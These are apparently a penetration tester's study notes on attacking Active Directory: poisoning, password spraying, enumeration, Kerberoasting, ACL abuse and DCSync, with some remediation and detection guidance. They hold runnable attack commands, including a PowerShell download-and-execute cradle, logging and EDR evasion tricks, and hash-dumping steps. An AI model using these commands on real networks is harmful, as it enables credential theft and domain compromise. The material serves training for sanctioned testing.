# Active Directory Enumeration & Attacks
## Introduction to Active Directory
AD is Microsoft's directory service — it's been around since Windows Server 2000, built on top of x.500 and LDAP. Think of it as the backbone of basically every Windows enterprise environment you'll encounter. It handles authentication, stores all the objects (users, computers, groups, GPOs, the works), and ties everything together under one roof.
It holds around **43% of the market share** for enterprise IAM. And in the last two years Microsoft's racked up over **2,000 reported vulnerabilities** tied to CVEs. The whole design philosophy is "make information easy to find and access" — which is great for admins but even better for us.
> The whole point of getting a foothold in someone's AD environment is to **escalate privileges** — moving laterally or vertically until you own the domain. One thing that tripped me up early: having SYSTEM-level access on a domain-joined host is basically the same as having a domain user account. That machine account can enum AD, Kerberoast, ASREPRoast, run Inveigh, do token impersonation, ACL attacks — all of it.
Common ways to land SYSTEM: remote exploits (MS08-067, EternalBlue, BlueKeep), abusing `SeImpersonate` with Juicy Potato, local privesc flaws, or just getting local admin and running PsExec.
### AD Structure
AD DS is where all the objects live — users, groups, machines, permissions, policies. Honestly the best mental model is a phone book for the entire enterprise. Authentication goes through Kerberos tickets, though non-Windows devices can also hit it via RADIUS or LDAP.
The **NTDS.dit** file is the crown jewels. It stores every AD object including password hashes. Default path: `%SystemRoot%\NTDS\Ntds.dit`. Get this file and you own everything.
| Component | Description |
| --- | --- |
| **Forest** | Top-level container. A collection of domains sharing a namespace, schema, and trust relationships. |
| **Domain** | A structure within a forest — holds users, computers, groups, etc. |
| **Organizational Unit** | Container for organizing objects. GPOs get applied at this level. |
| **Domain Controller (DC)** | Runs AD DS. Handles auth, replication, GPO enforcement. Hosts the NTDS.dit. |
| **Schema** | Defines every object class and attribute in the forest. Shared across all domains. |
| **Global Catalog** | A DC holding a full copy of its own domain + partial copies of other domains in the forest. |
| **FSMO Roles** | Five special roles: Schema Master, Domain Naming Master, RID Master, PDC Emulator, Infrastructure Master. |
### Key Protocols
| Protocol | Port | What it does |
| --- | --- | --- |
| **Kerberos** | 88/TCP+UDP | Default auth mechanism. Ticket-based: TGT → TGS → service access. |
| **LDAP** | 389/TCP+UDP | Query and modify AD objects. |
| **LDAPS** | 636/TCP | LDAP over SSL/TLS. |
| **DNS** | 53/TCP+UDP | Name resolution. AD-integrated DNS zones are stored in AD itself. |
| **MSRPC** | 135/TCP | Remote procedure calls. |
| **SMB** | 445/TCP | File shares, named pipes, admin shares (C$, ADMIN$, IPC$). |
| **Global Catalog** | 3268/TCP | LDAP queries that span the entire forest. |
## External Reconnaissance
Before you touch the internal network, there's a ton you can gather from the outside. The module breaks it into a few categories:
| What you're after | Where to look |
| --- | --- |
| **IP Space** | ASN lookups, netblocks, cloud presence, hosting providers, DNS records |
| **Domain Info** | Subdomains, publicly-facing services, what defenses might be in place |
| **Schema Format** | Email naming conventions (jsmith? john.smith?), AD username formats, password policies |
| **Data Disclosures** | Published files with metadata (.pdf, .docx), intranet links, creds accidentally pushed to GitHub |
| **Breach Data** | Leaked usernames, passwords, hashes from public breaches |
### ASN / IP & Domain Data
**BGP Toolkit** (bgp.he.net) is great for ASN lookups, IP ranges, DNS records, mail servers. Cross-reference with **viewdns.info** to validate.
```bash
nslookup ns1.<DOMAIN>
nslookup ns2.<DOMAIN>
```
### Google Dorking & Email Harvesting
```text
# Find documents with metadata
filetype:pdf inurl:<DOMAIN>

# Find email addresses / naming conventions
intext:"@<DOMAIN>" inurl:<DOMAIN>
```
**linkedin2username** is handy for scraping LinkedIn to generate username lists in different formats — `flast`, `first.last`, `f.last`, etc. You'll want these for spraying later.
### Credential Hunting with Dehashed
```bash
sudo python3 dehashed.py -q <DOMAIN> -p
```
You get back emails, usernames, passwords (sometimes cleartext), hashes, and which breach DB they came from. Try anything you find against Citrix, RDS, OWA, O365, VPN — whatever login portals exist.
## Initial Domain Enumeration
So you're on an attack host inside the network. No credentials yet. The goal here is just to figure out what's around you — hosts, services, anything that'll give you a way in.
### Passive Traffic Capture
```bash
# Wireshark for GUI-based capture
sudo -E wireshark

# tcpdump for CLI packet capture
sudo tcpdump -i <INTERFACE>
```
You're looking for **ARP** requests/replies (tells you which hosts are alive) and **MDNS** packets (gives you hostnames). On Windows, `pktmon.exe` works as a built-in alternative if you're on 10+.
![Wireshark capture](../images/img_009.png)
### Responder — Analyze Mode
```bash
# Passive listen — no poisoning
sudo responder -I <INTERFACE> -A
```
The `-A` flag is key here — it puts Responder in analyze mode so it just listens. No poisoning, no responses. It'll pick up LLMNR, NBT-NS, and MDNS requests flowing across the wire so you can map what's happening without tipping anyone off.
### Active Host Discovery
```bash
# ICMP sweep: -a alive, -s stats, -g generate, -q quiet
fping -asgq <SUBNET>/<CIDR>
```
### Nmap Service Scanning
```bash
# Scan discovered hosts from a list
sudo nmap -v -A -iL hosts.txt -oN host-enum

# Target specific host
nmap -A <TARGET_IP>
```
You're hunting for DCs (look for ports 53, 88, 389, 636, 3268 all open on one box), legacy OS versions, and — this one's important — SMB signing status. If signing is disabled, that opens the door for relay attacks.
### Kerbrute User Enumeration
This is honestly one of the stealthiest ways to enumerate valid usernames. It works through Kerberos Pre-Authentication and **doesn't** generate event ID 4625 (logon failure). It only triggers 4768 — way less likely to set off alarms.
```bash
# Install
sudo git clone https://github.com/ropnop/kerbrute.git
cd kerbrute && sudo make all
sudo mv kerbrute_linux_amd64 /usr/local/bin/kerbrute

# Enumerate valid usernames
kerbrute userenum -d <DOMAIN> --dc <DC_IP> <WORDLIST> -o valid_users.txt
```

## LLMNR/NBT-NS Poisoning
### How It Works
> **LLMNR** (Link-Local Multicast Name Resolution) runs on port **5355/UDP**. **NBT-NS** (NetBIOS Name Service) is on **137/UDP**. They're both fallback protocols — when DNS can't resolve a name, the machine broadcasts to the local network asking "hey, does anyone know where this is?" And literally anyone can reply.
Here's how the attack works: some user mistypes a hostname (like `\\printer01` instead of `\\printserver`) and DNS comes back with nothing. So the machine falls back to LLMNR/NBT-NS — basically shouting the name out to the entire local network. We answer that broadcast, the victim sends us their NTLMv2 hash trying to authenticate, and now we've got something to crack.
Quick but important: NTLMv2 hashes **can't** be used for pass-the-hash. You have to crack them offline.
### Responder — Linux
```bash
# Start poisoning (run in tmux while doing other work)
sudo responder -I <INTERFACE>

# Common flags
# -wf  Start WPAD proxy + fingerprint remote OS
# -v   Verbose output
# -F   Force NTLM auth on WPAD (may cause login prompt)
# -P   Force proxy auth

# Captured hashes saved to:
ls /usr/share/responder/logs/
# Format: (MODULE)-(HASH_TYPE)-(CLIENT_IP).txt
```
### Inveigh — Windows
#### PowerShell Version
```powershell
Import-Module .\Inveigh.ps1

# View available parameters
(Get-Command Invoke-Inveigh).Parameters

# Start LLMNR/NBT-NS poisoning with console + file output
Invoke-Inveigh Y -NBNS Y -ConsoleOutput Y -FileOutput Y
```
#### C# Version (InveighZero)
The PowerShell version works but the C# version is the one you actually want. It's got an interactive console — press ESC to drop into it.
```powershell
# Launch C# Inveigh
.\Inveigh.exe

# Press ESC to enter interactive console, then:
GET NTLMV2UNIQUE
GET NTLMV2USERNAMES
HELP
STOP
```
### Cracking NTLMv2 Hashes
```bash
# Hashcat mode 5600 for NTLMv2
hashcat -m 5600 <HASH_FILE> <WORDLIST>
```
### Remediation
**Disable LLMNR** via Group Policy: `Computer Configuration → Administrative Templates → Network → DNS Client → Turn OFF Multicast Name Resolution`
![LLMNR GPO](../images/img_015.png)
**Disable NBT-NS** — this one's annoying because you can't do it through GPO directly. You have to do it per-interface (Network Properties → Advanced → WINS → Disable NetBIOS over TCP/IP) or push a startup script:
![NetBIOS disable](../images/img_016.png)
```powershell
$regkey = "HKLM:SYSTEM\CurrentControlSet\services\NetBT\Parameters\Interfaces"
Get-ChildItem $regkey | foreach {
    Set-ItemProperty -Path "$regkey\$($_.pschildname)" -Name NetbiosOptions -Value 2 -Verbose
}
```
Other mitigations: turn on SMB Signing, deploy 802.1X NAC, enforce strong passwords (14+ characters).
## Password Spraying
> **Always enumerate the password policy first.** Seriously. Know the lockout threshold, the observation window, and the complexity requirements before you spray anything. I've seen people lock out hundreds of accounts because they didn't check. Don't be that person.
### Password Policy Enumeration
#### From Linux
```bash
# Credentialed — CrackMapExec
crackmapexec smb <DC_IP> -u <USERNAME> -p <PASSWORD> --pass-pol

# SMB NULL Session — rpcclient
rpcclient -U "" -N <DC_IP>
rpcclient $> querydominfo
rpcclient $> getdompwinfo

# SMB NULL Session — enum4linux
enum4linux -P <DC_IP>

# enum4linux-ng (Python rewrite, JSON/YAML output)
enum4linux-ng -P <DC_IP> -oA <OUTPUT_PREFIX>

# LDAP Anonymous Bind — ldapsearch
ldapsearch -h <DC_IP> -x -b "DC=<DOMAIN_PART1>,DC=<DOMAIN_PART2>" -s sub "*" | grep -m 1 -B 10 pwdHistoryLength
```
#### From Windows
```powershell
# Built-in
net accounts

# PowerView
Import-Module .\PowerView.ps1
Get-DomainPolicy

# SMB NULL session from Windows
net use \\<DC_HOSTNAME>\ipc$ "" /u:""
net use \\<DC_HOSTNAME>\ipc$ "" /u:guest
```
### Building User Lists
There are a bunch of ways to pull usernames. Use whichever one works — some environments allow NULL sessions, others don't. Kerbrute is the stealthiest option by far.
```bash
# enum4linux — extract usernames
enum4linux -U <DC_IP> | grep "user:" | cut -f2 -d"[" | cut -f1 -d"]"

# rpcclient NULL session
rpcclient -U "" -N <DC_IP>
rpcclient $> enumdomusers

# CrackMapExec — unauthenticated
crackmapexec smb <DC_IP> --users

# CrackMapExec — credentialed
crackmapexec smb <DC_IP> -u <USERNAME> -p <PASSWORD> --users

# LDAP Anonymous Bind — ldapsearch
ldapsearch -h <DC_IP> -x -b "DC=<D1>,DC=<D2>" -s sub "(&(objectclass=user))" | grep sAMAccountName: | cut -f2 -d" "

# windapsearch
./windapsearch.py --dc-ip <DC_IP> -u "" -U

# Kerbrute — stealthy, no 4625 events
kerbrute userenum -d <DOMAIN> --dc <DC_IP> <WORDLIST>
```
### Spraying from Linux
```bash
# rpcclient bash loop
for u in $(cat valid_users.txt); do
  rpcclient -U "$u%<PASSWORD>" -c "getusername;quit" <DC_IP> | grep Authority
done

# Kerbrute — via Kerberos Pre-Auth (stealthier)
kerbrute passwordspray -d <DOMAIN> --dc <DC_IP> valid_users.txt <PASSWORD>

# CrackMapExec
crackmapexec smb <DC_IP> -u valid_users.txt -p <PASSWORD> | grep +

# Local admin hash spray across subnet
crackmapexec smb --local-auth <SUBNET>/<CIDR> -u administrator -H <NTLM_HASH> | grep +
```
### Spraying from Windows
```powershell
Import-Module .\DomainPasswordSpray.ps1

# Auto-generates user list, checks lockout thresholds
Invoke-DomainPasswordSpray -Password <PASSWORD> -OutFile spray_success -ErrorAction SilentlyContinue
```
The nice thing about DomainPasswordSpray is it auto-generates the user list and actually checks lockout thresholds before spraying. Way safer than doing it manually.
### Mitigations & Detection
| Mitigation | Details |
| --- | --- |
| **MFA** | Push, OTP, RSA key, SMS — whatever, just put it on all external portals. |
| **Restrict Access** | Principle of least privilege. Fewer accounts = smaller spray surface. |
| **Separate Admin Accounts** | Privileged users shouldn't be using their DA creds to check email. |
| **Password Hygiene** | Passphrases, password filters that block dictionary words and seasonal patterns (Summer2024!, Winter2023!). |
**Detection:** Event ID **4625** (logon failure) catches SMB spraying. Event ID **4771** (Kerberos pre-auth failed) catches Kerbrute-style sprays.
## Enumerating Security Controls
Before you start running tools, check what's watching. The last thing you want is to get Defender-flagged five minutes in.
```powershell
# Windows Defender
Get-MpComputerStatus
# Check RealTimeProtectionEnabled, BehaviorMonitorEnabled, AntivirusEnabled

# AppLocker
Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections

# PowerShell Language Mode
$ExecutionContext.SessionState.LanguageMode
# "FullLanguage" = unrestricted, "ConstrainedLanguage" = locked down

# LAPS — LAPSToolkit
Find-LAPSDelegatedGroups
Find-AdmPwdExtendedRights
Get-LAPSComputers
```

## Credentialed Enumeration — Linux
Once you've got a valid credential pair, things open up fast. Here's the toolkit from a Linux attack box.
### CrackMapExec
CME is the Swiss Army knife for AD from Linux. It does a bit of everything.
```bash
# Enumerate domain users
crackmapexec smb <DC_IP> -u <USERNAME> -p <PASSWORD> --users

# Enumerate domain groups
crackmapexec smb <DC_IP> -u <USERNAME> -p <PASSWORD> --groups

# Enumerate logged-on users
crackmapexec smb <TARGET_IP> -u <USERNAME> -p <PASSWORD> --loggedon-users

# Enumerate shares
crackmapexec smb <DC_IP> -u <USERNAME> -p <PASSWORD> --shares

# Spider shares for interesting files
crackmapexec smb <DC_IP> -u <USERNAME> -p <PASSWORD> -M spider_plus --share '<SHARE_NAME>'
```
### SMBMap
```bash
# List shares with permissions
smbmap -u <USERNAME> -p <PASSWORD> -d <DOMAIN> -H <DC_IP>

# Recursive directory listing
smbmap -u <USERNAME> -p <PASSWORD> -d <DOMAIN> -H <DC_IP> -R '<SHARE_NAME>' --dir-only
```
### rpcclient
```bash
# NULL session
rpcclient -U "" -N <DC_IP>

# Authenticated session
rpcclient -U "<USERNAME>%<PASSWORD>" <DC_IP>

# Useful commands:
rpcclient $> enumdomusers
rpcclient $> queryuser 0x<RID_HEX>
rpcclient $> querygroup 0x<RID_HEX>
rpcclient $> enumdomgroups
rpcclient $> querydominfo
rpcclient $> getdompwinfo
rpcclient $> netshareenum
rpcclient $> netshareenumall
rpcclient $> querydispinfo
```
### Impacket — psexec / wmiexec
`psexec.py` gives you a SYSTEM shell but it creates a service via SMB — pretty noisy. `wmiexec.py` goes through WMI and is way stealthier, though the shell isn't fully interactive.
```bash
# psexec.py — SYSTEM shell (creates a service via SMB, noisier)
psexec.py <DOMAIN>/<USERNAME>:'<PASSWORD>'@<TARGET_IP>

# wmiexec.py — local admin shell (WMI, stealthier)
wmiexec.py <DOMAIN>/<USERNAME>:'<PASSWORD>'@<TARGET_IP>
```
### Windapsearch
```bash
# Enumerate Domain Admins
python3 windapsearch.py --dc-ip <DC_IP> -u <USERNAME>@<DOMAIN> -p <PASSWORD> --da

# Enumerate Privileged Users
python3 windapsearch.py --dc-ip <DC_IP> -u <USERNAME>@<DOMAIN> -p <PASSWORD> -PU
```
### BloodHound.py
The Python ingestor lets you collect BH data from a non-domain-joined Linux box. Run it, zip the JSON files, and import into the GUI.
```bash
# Run Python ingestor from non-domain-joined host
sudo bloodhound-python -u '<USERNAME>' -p '<PASSWORD>' -ns <DC_IP> -d <DOMAIN> -c all

# Zip results for import
zip -r bh_data.zip *.json

# Start Neo4j and BloodHound GUI
sudo neo4j start
bloodhound
```

## Credentialed Enumeration — Windows
### Active Directory PowerShell Module
Built-in stuff first. If the AD module is available you don't even need to import anything special.
```powershell
# Import AD module
Import-Module ActiveDirectory

# Domain information
Get-ADDomain

# Forest information
Get-ADForest

# Find accounts with SPNs (Kerberoastable)
Get-ADUser -Filter {ServicePrincipalName -ne "$null"} -Properties ServicePrincipalName

# Enumerate trust relationships
Get-ADTrust -Filter *

# Group membership
Get-ADGroup -Filter * | select name
Get-ADGroupMember -Identity "<GROUP_NAME>"

# Detailed user info
Get-ADUser -Identity <USERNAME> -Properties *
```
### PowerView
PowerView is the workhorse. There's a LOT of cmdlets here but these are the ones you'll use constantly.
```powershell
Import-Module .\PowerView.ps1

# ── Domain & User Enumeration ──
Get-Domain
Get-DomainUser -Identity <USERNAME> -Domain <DOMAIN> | Select-Object -Property name,samaccountname,description,memberof,whencreated,pwdlastset,lastlogontimestamp,accountexpires,admincount,userprincipalname,serviceprincipalname,useraccountcontrol

# ── Group Enumeration ──
Get-DomainGroupMember -Identity "Domain Admins" -Recurse
Get-DomainGroup | select name

# ── Trust Enumeration ──
Get-DomainTrust
Get-DomainTrustMapping

# ── Admin Access ──
Test-AdminAccess -ComputerName <HOSTNAME>
Find-LocalAdminAccess -Verbose

# ── SPN / Kerberoasting ──
Get-DomainUser -SPN -Properties samaccountname,ServicePrincipalName

# ── SID Conversion ──
Convert-NameToSid <USERNAME>
Convert-SidToName <SID>

# ── Share & Computer Enumeration ──
Find-DomainShare
Find-DomainShare -CheckShareAccess
Get-DomainComputer | select dnshostname,operatingsystem
Find-InterestingDomainShareFile

# ── GPO Enumeration ──
Get-DomainGPO | select displayname

# ── Password Policy ──
Get-DomainPolicy

# ── Accounts with PASSWD_NOTREQD ──
Get-DomainUser -UACFilter PASSWD_NOTREQD | Select-Object samaccountname,useraccountcontrol

# ── Accounts with passwords in description ──
Get-DomainUser * | Select-Object samaccountname,description | Where-Object {$_.Description -ne $null}

# ── Foreign group members (cross-domain) ──
Get-DomainForeignGroupMember -Domain <TARGET_DOMAIN>

# ── ASREPRoastable users ──
Get-DomainUser -PreauthNotRequired | select samaccountname,userprincipalname,useraccountcontrol

# ── Local group membership on remote hosts ──
Get-NetLocalGroupMember -ComputerName <HOSTNAME> -GroupName "Remote Desktop Users"
Get-NetLocalGroupMember -ComputerName <HOSTNAME> -GroupName "Remote Management Users"
Get-NetLocalGroupMember -ComputerName <HOSTNAME> -GroupName Administrators
```
### SharpView
SharpView is the .NET port of PowerView. Same functionality, but it runs as an EXE — so when PowerShell is locked down (Constrained Language Mode) or AppLocker blocks .ps1 imports, SharpView still works.
```powershell
.\SharpView.exe Get-DomainUser -Help
.\SharpView.exe Get-DomainUser -Identity <USERNAME>
.\SharpView.exe Get-DomainGroup -Identity "Domain Admins"
.\SharpView.exe Get-DomainGroupMember -Identity "Domain Admins" -Recurse
.\SharpView.exe Get-DomainTrust
.\SharpView.exe Get-DomainUser -SPN
.\SharpView.exe Get-DomainObjectAcl -Identity <USERNAME>
.\SharpView.exe Convert-NameToSid <USERNAME>
.\SharpView.exe Convert-SidToName <SID>
.\SharpView.exe Test-AdminAccess -ComputerName <HOSTNAME>
.\SharpView.exe Find-LocalAdminAccess
.\SharpView.exe Get-DomainGPO | findstr displayname
.\SharpView.exe Get-DomainComputer -Identity <HOSTNAME>
```
### SharpHound / BloodHound
```powershell
# Collect all data
.\SharpHound.exe -c All --zipfilename <OUTPUT_NAME>
```
Once you've got the zip, upload it into BH. Click the upload button on the right side and select your file.
![BloodHound upload](../images/img_022.png)
Now you can run queries. The built-in "Find Shortest Paths to Domain Admins" is usually the first thing worth checking.
![BloodHound paths](../images/img_023.png)
Some handy custom Cypher queries:
```text
# WinRM access paths
MATCH p1=shortestPath((u1:User)-[r1:MemberOf*1..]->(g1:Group))
MATCH p2=(u1)-[:CanPSRemote*1..]->(c:Computer)
RETURN p2

# SQL Admin access paths
MATCH p1=shortestPath((u1:User)-[r1:MemberOf*1..]->(g1:Group))
MATCH p2=(u1)-[:SQLAdmin*1..]->(c:Computer)
RETURN p2
```
### Snaffler
Snaffler crawls all readable shares looking for credentials, interesting configs, private keys — all the stuff people leave lying around. It's fast and the output categorization is solid.
```powershell
# Run with console output
.\Snaffler.exe -d <DOMAIN> -s -v data

# Run with log file
.\Snaffler.exe -s -d <DOMAIN> -o snaffler.log -v data
```

## Living Off the Land
When you can't (or don't want to) upload tools. Everything here is built into Windows.
### Basic Host & PowerShell Enumeration
```powershell
# ── Basic Host Info ──
hostname
[System.Environment]::OSVersion.Version
systeminfo
ipconfig /all
set
echo %USERDOMAIN%
echo %logonserver%

# ── PowerShell ──
Get-Module
Get-ExecutionPolicy -List
Set-ExecutionPolicy Bypass -Scope Process

# Read PowerShell command history
Get-Content C:\Users\<USERNAME>\AppData\Roaming\Microsoft\Windows\Powershell\PSReadline\ConsoleHost_history.txt

# Download and execute cradle
powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('<URL>'); <COMMAND>"
```
### PowerShell Downgrade for Evasion
> Dropping to PowerShell v2 bypasses **Script Block Logging** and **Module Logging** entirely. The downgrade itself gets logged (you can see a new PS session started), but after that — nothing. It's a quick and dirty way to fly under the radar.
```powershell
Get-host                        # Check current version
powershell.exe -version 2       # Downgrade to v2
Get-host                        # Confirm v2
```
### Checking Defenses & Network
```powershell
# Firewall status
netsh advfirewall show allprofiles

# Windows Defender
sc query windefend
Get-MpComputerStatus

# Other logged-on users
qwinsta

# ARP table / routing table
arp -a
route print
netstat -ano
```
### WMI Commands
WMI dumps can tell you a lot about a box. Patches, processes, domain info — it's all there.
```powershell
# Installed patches
wmic qfe get Caption,Description,HotFixID,InstalledOn

# Computer info
wmic computersystem get Name,Domain,Manufacturer,Model,Username,Roles /format:List

# Running processes
wmic process list /format:list

# Domain info
wmic ntdomain list /format:list

# User accounts / groups
wmic useraccount list /format:list
wmic group list /format:list

# Domain controller details
wmic ntdomain get Caption,Description,DnsForestName,DomainName,DomainControllerAddress
```
### Net Commands
> **Quick evasion trick:** type `net1` instead of `net`. Some EDR products specifically watch for the `net` command string. But `net1.exe` is the actual binary that `net.exe` calls under the hood — same output, less detection.
```powershell
# Password policy
net accounts
net accounts /domain

# Domain groups
net group /domain
net group "Domain Admins" /domain
net group "Domain Controllers" /domain

# Local groups
net localgroup
net localgroup Administrators

# Shares
net share

# User details
net user <USERNAME> /domain
net user /domain

# Computers / resources
net view
net view /all /domain
net view \\<COMPUTER> /ALL
```
### Dsquery
Dsquery is a built-in Windows binary — no imports needed. It's especially useful for filtering by UAC bit flags.
```powershell
# List all users / computers
dsquery user
dsquery computer

# Wildcard search
dsquery * -filter "(objectClass=*)" -attr *

# Find users with PASSWD_NOTREQD (UAC bit 32)
dsquery * -filter "(&(objectCategory=person)(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=32))" -attr distinguishedName userAccountControl

# Find Domain Controllers (UAC bit 8192)
dsquery * -filter "(userAccountControl:1.2.840.113556.1.4.803:=8192)" -limit 5 -attr sAMAccountName

# Find trusted-for-delegation (UAC bit 524288)
dsquery * -filter "(userAccountControl:1.2.840.113556.1.4.803:=524288)" -attr distinguishedName userAccountControl
```
> **LDAP Matching Rules:** `1.2.840.113556.1.4.803` = BIT_AND (all bits must match), `1.2.840.113556.1.4.804` = BIT_OR (any bit matches), `1.2.840.113556.1.4.1941` = IN_CHAIN (recursive group membership — super useful).
Here are the common UAC values you'll run into:
![UAC values](../images/img_031.png)
The big ones: 2 = Disabled, 32 = PASSWD_NOTREQD, 512 = Normal Account, 8192 = SERVER_TRUST_ACCOUNT (DCs), 65536 = DONT_EXPIRE_PASSWORD, 4194304 = DONT_REQ_PREAUTH (ASREPRoastable), 524288 = TRUSTED_FOR_DELEGATION.
## Kerberoasting
> Here's the deal with Kerberoasting: any domain user can request a TGS ticket for any service that has an SPN registered. That ticket is encrypted with the service account's NTLM hash. So if the password is weak, you can crack it offline. The targets are **user accounts** with SPNs — not machine accounts, since those have 128-character random passwords.
### From Linux — GetUserSPNs.py
```bash
# List SPN accounts
GetUserSPNs.py -dc-ip <DC_IP> <DOMAIN>/<USERNAME>

# Request all TGS tickets
GetUserSPNs.py -dc-ip <DC_IP> <DOMAIN>/<USERNAME> -request

# Request ticket for specific user
GetUserSPNs.py -dc-ip <DC_IP> <DOMAIN>/<USERNAME> -request-user <SPN_USER> -outputfile <OUTPUT_FILE>

# Crack TGS hash (mode 13100 for RC4)
hashcat -m 13100 <HASH_FILE> <WORDLIST>

# Validate cracked credentials
crackmapexec smb <DC_IP> -u <SPN_USER> -p <CRACKED_PASSWORD>
```
### Semi-Manual — setspn + Mimikatz
Sometimes you can't run Rubeus or PowerView. In that case, you can do it the hard way with built-in tools + Mimikatz.
```powershell
# List all SPNs in the domain
setspn.exe -Q */*

# Request a specific TGS ticket via PowerShell
Add-Type -AssemblyName System.IdentityModel
New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList "<SPN_STRING>"

# Request ALL TGS tickets at once
setspn.exe -T <DOMAIN> -Q */* | Select-String '^CN' -Context 0,1 | % { New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList $_.Context.PostContext[0].Trim() }

# Extract tickets from memory with Mimikatz
mimikatz # base64 /out:true
mimikatz # kerberos::list /export
```
Then convert on Linux:
```bash
# Decode base64 blob to .kirbi
echo "<BASE64_BLOB>" | tr -d \\n
cat encoded_file | base64 -d > ticket.kirbi

# Convert .kirbi to hashcat format
python2.7 kirbi2john.py ticket.kirbi

# Fix format for hashcat
sed 's/\$krb5tgs\$\(.*\):\(.*\)/\$krb5tgs\$23\$\*\1\*\$\2/' crack_file > ticket_hashcat

# Crack
hashcat -m 13100 ticket_hashcat <WORDLIST>
```
### PowerView — Kerberoasting
```powershell
Import-Module .\PowerView.ps1

# List all users with SPNs
Get-DomainUser * -spn | select samaccountname

# Get ticket for specific user in Hashcat format
Get-DomainUser -Identity <SPN_USER> | Get-DomainSPNTicket -Format Hashcat

# Export ALL SPN tickets to CSV
Get-DomainUser * -SPN | Get-DomainSPNTicket -Format Hashcat | Export-Csv .\tickets.csv -NoTypeInformation
```
### Rubeus — Kerberoasting
Rubeus is honestly the easiest way to Kerberoast on Windows. The `/stats` flag is great for scoping before you actually pull tickets.
```powershell
# View Kerberoasting statistics
.\Rubeus.exe kerberoast /stats

# Target only admin accounts
.\Rubeus.exe kerberoast /ldapfilter:'admincount=1' /nowrap

# Target specific user
.\Rubeus.exe kerberoast /user:<SPN_USER> /nowrap

# Force RC4 encryption (does NOT work on Server 2019 DCs)
.\Rubeus.exe kerberoast /tgtdeleg /nowrap
```
The `/tgtdeleg` trick forces the ticket to be RC4 even if the account supports AES — but heads up, it doesn't work on Server 2019+ DCs.
### Encryption Type Analysis
```powershell
# Check supported encryption types
Get-DomainUser <SPN_USER> -Properties samaccountname,serviceprincipalname,msds-supportedencryptiontypes
```
| Hashcat Mode | Encryption | Speed |
| --- | --- | --- |
| `13100` | RC4 (TGS-REP etype 23) | Fast — this is what you want |
| `19700` | AES-256 (TGS-REP etype 18) | Way slower to crack |
On the detection side — DCs can be configured to log TGS requests. Look for Event ID 4769.
![Kerberos audit GPO](../images/img_037.png)
## ACL Enumeration & Attacks
> Every AD object has a **DACL** (Discretionary Access Control List) made up of **ACEs** (Access Control Entries). These define who can do what to that object. The juicy ones to look for: **ForceChangePassword**, **GenericWrite**, **GenericAll**, **WriteDacl**, **WriteOwner**, and **Self (Self-Membership)**. ACL attack chains through nested groups are really common — BH is your best friend here.
![ADUC permissions](../images/img_042.png)
### ACL Enumeration
```powershell
Import-Module .\PowerView.ps1

# Convert username to SID
$sid = Convert-NameToSid <USERNAME>

# Find all ACEs for this SID
Get-DomainObjectACL -Identity * | ? {$_.SecurityIdentifier -eq $sid}

# With GUIDs resolved to readable names
Get-DomainObjectACL -ResolveGUIDs -Identity * | ? {$_.SecurityIdentifier -eq $sid}

# Resolve a GUID to right name manually
$guid = "<GUID>"
Get-ADObject -SearchBase "CN=Extended-Rights,$((Get-ADRootDSE).ConfigurationNamingContext)" -Filter {ObjectClass -like 'ControlAccessRight'} -Properties * | Select Name,DisplayName,DistinguishedName,rightsGuid | ? {$_.rightsGuid -eq $guid} | fl
```
In **BloodHound**: set your user as the starting node → Node Info → *Outbound Control Rights* → First Degree / Transitive Object Control. This shows you everything your compromised user can reach through ACL chains.
### ForceChangePassword
If you've got ForceChangePassword rights on a user, you can just... change their password. No need to know the old one.
```powershell
# Create credential object
$SecPassword = ConvertTo-SecureString '<CURRENT_PASSWORD>' -AsPlainText -Force
$Cred = New-Object System.Management.Automation.PSCredential('<DOMAIN>\<USERNAME>', $SecPassword)

# Set new password on target
$targetPassword = ConvertTo-SecureString '<NEW_PASSWORD>' -AsPlainText -Force
Set-DomainUserPassword -Identity <TARGET_USER> -AccountPassword $targetPassword -Credential $Cred -Verbose
```
### GenericWrite — Add to Group
GenericWrite on a group lets you add anyone to it. If that group has interesting privileges somewhere — say, local admin on a server — you're in.
```powershell
$SecPassword = ConvertTo-SecureString '<PASSWORD>' -AsPlainText -Force
$Cred = New-Object System.Management.Automation.PSCredential('<DOMAIN>\<USERNAME>', $SecPassword)

# Add user to group
Add-DomainGroupMember -Identity '<GROUP_NAME>' -Members '<USERNAME_TO_ADD>' -Credential $Cred -Verbose

# Verify
Get-DomainGroupMember -Identity "<GROUP_NAME>" | Select MemberName
```
### GenericAll — Targeted Kerberoasting via Fake SPN
GenericAll on a user means you can do anything to that account — including setting an SPN on it and then Kerberoasting it. Set the SPN, grab the hash, crack it, clean up.
```powershell
# Set a fake SPN on target user
Set-DomainObject -Credential $Cred -Identity <TARGET_USER> -SET @{serviceprincipalname='notahacker/LEGIT'} -Verbose

# Kerberoast the target
.\Rubeus.exe kerberoast /user:<TARGET_USER> /nowrap
```
![BH attack path](../images/img_046.png)
### Cleanup
Always clean up after ACL attacks. Remove the fake SPN, undo group additions — document exactly what you changed so the client can verify.
```powershell
# Remove fake SPN
Set-DomainObject -Credential $Cred -Identity <TARGET_USER> -Clear serviceprincipalname -Verbose

# Remove user from group
Remove-DomainGroupMember -Identity "<GROUP_NAME>" -Members '<USERNAME>' -Credential $Cred -Verbose
```

## DCSync Attack
> DCSync pretends to be a Domain Controller and asks for password hashes through the replication protocol. You need two specific rights on the domain object: **DS-Replication-Get-Changes** and **DS-Replication-Get-Changes-All**. By default only DAs, EAs, Administrators, and DC machine accounts have these — but it's not uncommon to find other accounts with them too.
#### Check Replication Rights
```powershell
$sid = "<USER_SID>"
Get-ObjectAcl "DC=<D1>,DC=<D2>" -ResolveGUIDs | ? { ($_.ObjectAceType -match 'Replication-Get')} | ? {$_.SecurityIdentifier -match $sid} | select AceQualifier, ObjectDN, ActiveDirectoryRights, SecurityIdentifier, ObjectAceType | fl
```
#### From Linux — secretsdump.py
```bash
# Full DCSync — all hashes
secretsdump.py -outputfile <OUTPUT_PREFIX> -just-dc <DOMAIN>/<USERNAME>@<DC_IP>

# Useful flags:
# -just-dc-ntlm         NTLM hashes only
# -just-dc-user <USER>  Specific user only
# -pwd-last-set          Include password last set date
# -history               Include password history
# -user-status           Include account enabled/disabled
```
#### From Windows — Mimikatz
```powershell
# If running as a different user
runas /netonly /user:<DOMAIN>\<USERNAME> powershell

# Mimikatz DCSync
.\mimikatz.exe
